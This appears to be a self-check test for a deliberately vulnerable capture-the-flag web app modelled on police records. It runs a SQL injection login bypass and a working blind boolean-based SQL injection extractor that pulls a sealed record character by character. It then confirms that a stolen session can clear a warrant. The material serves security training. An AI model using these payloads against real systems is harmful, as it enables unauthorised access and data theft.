// Self-check: boots the real server and verifies the classic SQLi login bypass (k1),
// the boolean-based blind extraction of the sealed record (k2) and the warrant clear impact (k3).
import assert from "node:assert/strict";
import { createVcpdServer } from "../app/server.js";

const FLAG1 = "RP{vcpd-records_k1_selftest}";
const FLAG2 = "RP{vcpd-records_k2_selftest}";
const events = [];
const srv = createVcpdServer({
  getFlag: () => FLAG1,
  getSealedFlag: () => FLAG2,
  emitEvent: async (event, evidence) => {
    events.push({ event, evidence });
    return { ok: true, status: 200 };
  },
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const login = (badgeId, pin = "x") =>
  fetch(base + "/api/login", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ badgeId, pin }) });
const search = (c) => fetch(`${base}/api/records/search?case=${encodeURIComponent(c)}`);

try {
  assert.equal((await fetch(base + "/health")).status, 200);
  assert.match(await (await fetch(base + "/")).text(), /Officer login/);
  assert.match(await (await fetch(base + "/records")).text(), /Public case lookup/);

  // --- k1: classic, error-based SQLi on login ---
  const err = await login("'");
  assert.equal(err.status, 500);
  assert.ok((await err.json()).detail, "login must leak the SQL error (error-based)");
  assert.equal((await login("VCPD-101", "0000")).status, 401);
  const bypass = await login("' OR '1'='1' --");
  assert.equal(bypass.status, 200);
  assert.equal((await bypass.json()).access_key, FLAG1);
  const cookie = bypass.headers.get("set-cookie").split(";")[0];

  // --- k2: blind lookup — only 200/404, never SQL error text ---
  assert.equal((await search("VCPD-1985-207")).status, 200);
  assert.equal((await search("VCPD-0000-000")).status, 404);
  assert.equal((await search("VCPD-1986-W")).status, 404, "sealed case must not be listed");
  const broken = await search("'");
  assert.equal(broken.status, 404);
  const brokenBody = await broken.text();
  assert.ok(!/sqlite|syntax|token|error/i.test(brokenBody), "blind endpoint must not leak SQL errors");
  assert.equal((await search("VCPD-1985-207' AND 1=1 --")).status, 200);
  assert.equal((await search("VCPD-1985-207' AND 1=2 --")).status, 404);

  // extract the sealed note by binary search on UNICODE(SUBSTR(...)), as a player's script would
  const truth = async (cond) => (await search(`VCPD-1985-207' AND (${cond}) --`)).status === 200;
  const target = "(SELECT sealed_note FROM incidents WHERE case_no='VCPD-1986-W')";
  let len = 0;
  while (await truth(`LENGTH(${target}) > ${len}`)) len++;
  let out = "";
  let requests = 0;
  for (let i = 1; i <= len; i++) {
    let lo = 32, hi = 126;
    while (lo < hi) {
      const mid = (lo + hi) >> 1;
      requests++;
      if (await truth(`UNICODE(SUBSTR(${target},${i},1)) > ${mid}`)) lo = mid + 1;
      else hi = mid;
    }
    out += String.fromCharCode(lo);
  }
  assert.equal(out, FLAG2, "blind extraction must recover the sealed flag");
  assert.ok(requests < 400, `extraction should stay practical (${requests} requests)`);
  // the story artifact is extractable the same way
  assert.ok(await truth(`(SELECT outcome FROM incidents WHERE case_no='VCPD-1986-W') = 'reassigned by automated review'`));

  // --- k3: impact needs an officer session ---
  const noAuth = await fetch(base + "/api/warrants/clear", { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ warrantId: "VCPD-1986" }) });
  assert.equal(noAuth.status, 401);
  assert.equal(events.length, 0);
  const clear = await fetch(base + "/api/warrants/clear", { method: "POST", headers: { "content-type": "application/json", cookie }, body: JSON.stringify({ warrantId: "VCPD-1986" }) });
  assert.equal(clear.status, 200);
  assert.equal(events.filter((e) => e.event === "impact.proven").length, 1);

  console.log(`OK: vcpd-records self-check passed (blind extraction: ${requests} requests)`);
} finally {
  srv.close();
}
